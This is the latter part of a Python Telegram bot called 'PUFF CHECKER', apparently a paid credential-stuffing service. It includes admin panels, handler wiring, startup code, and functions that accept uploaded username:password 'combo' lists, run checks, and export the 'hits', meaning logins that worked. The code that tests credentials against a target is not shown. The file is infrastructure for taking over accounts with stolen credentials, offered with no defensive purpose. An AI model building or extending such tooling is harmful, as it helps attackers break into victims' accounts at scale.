    for hits_file in OUTPUT_PATH.rglob("hits.txt"):
        try:
            all_hits.extend(hits_file.read_text(encoding="utf-8").splitlines())
        except Exception:
            pass

    if not all_hits:
        await q.message.reply_text("📭 No hits found across all sessions.")
        return

    ts       = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    out_path = Path(f"all_hits_{ts}.txt")
    out_path.write_text("\n".join(all_hits), encoding="utf-8")

    await q.message.reply_document(
        document=InputFile(out_path, filename=out_path.name),
        caption=f"💾 All hits export — {len(all_hits)} lines",
    )
    out_path.unlink(missing_ok=True)

# ══════════════════════════════════════════════════════════════════════════════
# §16  SHUTDOWN / RESTART
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_shutdown(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🛑 *SHUTDOWN BOT*\n\nAre you sure?",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=confirm_kb("adm_shutdown_confirm", "adm_back"),
    )
    return ST_ADMIN_SHUTDOWN_CONFIRM

async def cb_adm_shutdown_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()

    # Notify active users and save remaining combos
    for uid, sess in list(active_sessions.items()):
        if sess.get("running"):
            sess["stop_flag"] = True
            remaining_combos = list(sess["combo"])
            if remaining_combos:
                rem_path = Path(f"remaining_{uid}.txt")
                rem_path.write_text(
                    "\n".join(f"{u}:{p}" for u, p in remaining_combos),
                    encoding="utf-8",
                )
            try:
                await ctx.bot.send_message(uid, "⚠️ Bot is shutting down. Your remaining combos have been saved.")
            except TelegramError:
                pass

    save_all()
    await q.edit_message_text("🛑 Shutting down...")
    os._exit(0)
    return ConversationHandler.END

async def cb_adm_restart(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🔄 *RESTART BOT*\n\nAre you sure?",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=confirm_kb("adm_restart_confirm", "adm_back"),
    )
    return ST_ADMIN_RESTART_CONFIRM

async def cb_adm_restart_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()

    for uid, sess in list(active_sessions.items()):
        if sess.get("running"):
            sess["stop_flag"] = True
            try:
                await ctx.bot.send_message(uid, "⚠️ Bot is restarting. Your session has been saved.")
            except TelegramError:
                pass

    save_all()
    await q.edit_message_text("🔄 Restarting...")
    os.execv(sys.executable, [sys.executable] + sys.argv)
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# ADMIN BACK BUTTON
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_back(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return
    await q.edit_message_text(
        "🔧 *ADMIN PANEL*",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# GENERIC FALLBACK — handle unknown callbacks gracefully
# ══════════════════════════════════════════════════════════════════════════════
async def cb_unknown(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if update.callback_query:
        await update.callback_query.answer("⚠️ Unknown action.", show_alert=True)

# ══════════════════════════════════════════════════════════════════════════════
# ERROR HANDLER — PTB top-level
# ══════════════════════════════════════════════════════════════════════════════
async def error_handler(update: object, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    err = ctx.error
    if isinstance(err, Flood):
        log.warning(f"Flood control: retry after {err.retry_after}s")
        await asyncio.sleep(err.retry_after)
    else:
        log.error(f"PTB error: {err}", exc_info=err)

# ══════════════════════════════════════════════════════════════════════════════
# APPLICATION BUILDER + HANDLER WIRING
# ══════════════════════════════════════════════════════════════════════════════
def build_app() -> Application:
    app = (
        ApplicationBuilder()
        .token(BOT_TOKEN)
        .build()
    )

    # ── KEY CONVERSATION (start + key gate) ──────────────────────────────────
    key_conv = ConversationHandler(
        entry_points=[CommandHandler("start", cmd_start)],
        states={
            ST_AWAIT_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_key_input)],
        },
        fallbacks=[CommandHandler("start", cmd_start)],
        per_chat=False, per_user=True,
    )

    # ── SINGLE CHECK CONVERSATION ─────────────────────────────────────────────
    single_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_single_check, pattern="^single_check$")],
        states={
            ST_SINGLE_CHECK_USER: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_single_check_input)],
            ST_SINGLE_CHECK_PASS: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_single_check_pass)],
        },
        fallbacks=[CallbackQueryHandler(cb_back_main, pattern="^back_main$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN BAN CONVERSATION ────────────────────────────────────────────────
    ban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_ban, pattern="^adm_ban$")],
        states={
            ST_ADMIN_BAN_ID:     [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_ban_get_id)],
            ST_ADMIN_BAN_REASON: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_ban_get_reason)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN TEMP BAN CONVERSATION ───────────────────────────────────────────
    tempban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_tempban, pattern="^adm_tempban$")],
        states={
            ST_ADMIN_TEMPBAN_ID:     [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_get_id)],
            ST_ADMIN_TEMPBAN_DUR:    [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_get_dur)],
            ST_ADMIN_TEMPBAN_REASON: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_get_reason)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN UNBAN CONVERSATION ──────────────────────────────────────────────
    unban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_unban, pattern="^adm_unban$")],
        states={
            ST_ADMIN_UNBAN_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_unban_get_id)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN DEAUTH CONVERSATION ─────────────────────────────────────────────
    deauth_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_deauth, pattern="^adm_deauth$")],
        states={
            ST_ADMIN_DEAUTH_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_deauth_get_id)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN USER INFO CONVERSATION ──────────────────────────────────────────
    userinfo_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_userinfo, pattern="^adm_userinfo$")],
        states={
            ST_ADMIN_USERINFO_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_userinfo_get_id)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN ANNOUNCE CONVERSATION ───────────────────────────────────────────
    announce_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_announce, pattern="^adm_announce$")],
        states={
            ST_ADMIN_ANNOUNCE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, adm_announce_receive),
                MessageHandler(filters.PHOTO, adm_announce_receive),
                MessageHandler(filters.VIDEO, adm_announce_receive),
            ],
            ST_ADMIN_ANNOUNCE_CONFIRM: [
                CallbackQueryHandler(cb_adm_announce_confirm, pattern="^adm_announce_confirm$"),
            ],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN REGEN KEY CONVERSATION ──────────────────────────────────────────
    regenkey_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_regenkey, pattern="^adm_regenkey$")],
        states={
            ST_ADMIN_REGEN_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_regenkey_receive)],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN SHUTDOWN / RESTART CONVERSATIONS ────────────────────────────────
    shutdown_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_shutdown, pattern="^adm_shutdown$")],
        states={
            ST_ADMIN_SHUTDOWN_CONFIRM: [
                CallbackQueryHandler(cb_adm_shutdown_confirm, pattern="^adm_shutdown_confirm$"),
            ],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    restart_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_restart, pattern="^adm_restart$")],
        states={
            ST_ADMIN_RESTART_CONFIRM: [
                CallbackQueryHandler(cb_adm_restart_confirm, pattern="^adm_restart_confirm$"),
            ],
        },
        fallbacks=[CallbackQueryHandler(cb_adm_back, pattern="^adm_back$")],
        per_chat=False, per_user=True,
    )

    # ── REGISTER ALL ──────────────────────────────────────────────────────────
    for conv in (
        key_conv, single_conv, ban_conv, tempban_conv, unban_conv,
        deauth_conv, userinfo_conv, announce_conv, regenkey_conv,
        shutdown_conv, restart_conv,
    ):
        app.add_handler(conv)

    # Commands
    app.add_handler(CommandHandler("menu",  cmd_menu))
    app.add_handler(CommandHandler("admin", cmd_admin))

    # Simple callback handlers
    for pattern, handler in [
        ("^upload_combo$",         cb_upload_combo),
        ("^start_check$",          cb_start_check),
        ("^stop_check$",           cb_stop_check),
        ("^get_hits$",             cb_get_hits),
        ("^my_stats$",             cb_my_stats),
        ("^clear_session$",        cb_clear_session),
        ("^announcements$",        cb_announcements),
        ("^help$",                 cb_help),
        ("^back_main$",            cb_back_main),
        ("^adm_active$",           cb_adm_active),
        ("^adm_gstats$",           cb_adm_gstats),
        ("^adm_back$",             cb_adm_back),
        ("^adm_exporthits$",       cb_adm_exporthits),
        ("^adm_userlist",          cb_adm_userlist),
        ("^adm_logs",              cb_adm_logs),
    ]:
        app.add_handler(CallbackQueryHandler(handler, pattern=pattern))

    # Combo file / text upload
    app.add_handler(MessageHandler(
        (filters.Document.TXT | filters.TEXT) & ~filters.COMMAND,
        handle_combo_message,
    ))

    # Fallback for unknown callbacks
    app.add_handler(CallbackQueryHandler(cb_unknown))

    # Error handler
    app.add_error_handler(error_handler)

    return app

# ══════════════════════════════════════════════════════════════════════════════
# STARTUP
# ══════════════════════════════════════════════════════════════════════════════
async def _on_startup(app: Application) -> None:
    await app.bot.set_my_commands([
        BotCommand("start", "Open PUFF CHECKER / enter key"),
        BotCommand("menu",  "Main menu"),
        BotCommand("admin", "Admin panel (admins only)"),
    ])
    log.info(
        Fore.CYAN +
        "\n"
        "██████╗ ██╗   ██╗███████╗███████╗\n"
        "██╔══██╗██║   ██║██╔════╝██╔════╝\n"
        "██████╔╝██║   ██║█████╗  █████╗  \n"
        "██╔═══╝ ██║   ██║██╔══╝  ██╔══╝  \n"
        "██║     ╚██████╔╝██║     ██║     \n"
        "╚═╝      ╚═════╝ ╚═╝     ╚═╝     \n"
        "CHECKER — armed. polling."
    )

def main() -> None:
    load_all()

    app = build_app()
    app.post_init = _on_startup

    try:
        if WEBHOOK_URL:
            app.run_webhook(
                listen="0.0.0.0",
                port=8443,
                url_path=BOT_TOKEN,
                webhook_url=f"{WEBHOOK_URL}/{BOT_TOKEN}",
            )
        else:
            app.run_polling(drop_pending_updates=True)
    except KeyboardInterrupt:
        log.info("KeyboardInterrupt — flushing persistence...")
        save_all()
        # Notify active users
        log.info("Flush complete. Exiting.")
        sys.exit(0)

if __name__ == "__main__":
    main()
